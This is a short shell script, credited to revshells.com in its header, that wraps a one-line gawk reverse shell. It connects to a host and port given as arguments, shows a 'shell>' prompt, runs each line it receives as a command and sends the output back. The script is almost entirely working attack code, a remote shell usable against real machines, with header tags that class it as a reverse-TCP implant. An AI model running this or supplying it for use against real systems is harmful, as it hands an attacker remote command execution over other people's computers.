#!/bin/sh
# @file gawk-inet.sh
# @brief Gawk reads lines from its own network file, runs each one as a coprocess and sends back what it printed.
# @author Santiago Caicedo
#
# source: revshells.com, Awk
# mode: reverse-tcp
# needs: gawk
# expect: none
# gap: implant

exec gawk -v host="$1" -v port="$2" 'BEGIN {s = "/inet/tcp/0/" host "/" port; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
